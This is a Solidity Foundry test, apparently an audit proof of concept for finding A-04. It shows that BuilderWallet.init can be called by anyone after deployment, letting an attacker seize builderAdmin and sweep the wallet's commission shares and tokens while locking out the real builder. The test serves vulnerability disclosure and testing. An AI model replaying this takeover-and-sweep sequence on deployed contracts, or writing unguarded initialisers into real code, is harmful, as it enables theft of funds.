// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import "./BaseA.sol";
import {BuilderFactory, BuilderWallet} from "@contracts/RiskEngine.sol";

/// A-04: BuilderWallet.init has no caller check and no "already initialised" guard. Anyone can call it at any
/// time after BuilderFactory.deployBuilder, make themselves builderAdmin, and sweep the builder's fees.
contract A04_BuilderWalletInit is BaseA {
    address owner = makeAddr("factoryOwner");
    address builder = makeAddr("builderAdmin");
    address attacker = makeAddr("attacker");

    function setUp() public {
        _deploy();
        _depositBoth(lp, 1_000 ether);
    }

    function test_A04_anyoneCanReinitAndSweep() public {
        BuilderFactory bf = new BuilderFactory(owner);
        vm.prank(owner);
        BuilderWallet wallet = BuilderWallet(bf.deployBuilder(42, builder));
        assertEq(wallet.builderAdmin(), builder);
        assertEq(address(wallet), bf.predictBuilderWallet(42));

        // the wallet accrues builder fees: commission shares (CollateralTracker ERC20) and any plain token
        vm.prank(lp);
        ct0.transfer(address(wallet), 5 ether);
        ERC20S(t1).mint(address(wallet), 3 ether);
        uint256 shares = ct0.balanceOf(address(wallet));

        // attacker (no role) takes over and drains
        vm.startPrank(attacker);
        wallet.init(attacker);
        wallet.sweep(address(ct0), attacker);
        wallet.sweep(t1, attacker);
        vm.stopPrank();

        assertEq(wallet.builderAdmin(), attacker);
        assertEq(ct0.balanceOf(attacker), shares, "attacker took the builder's commission shares");
        assertEq(ERC20S(t1).balanceOf(attacker), 3 ether);
        assertEq(ct0.balanceOf(address(wallet)), 0);

        // the real builder is locked out
        vm.prank(builder);
        vm.expectRevert();
        wallet.sweep(address(ct0), builder);
    }
}
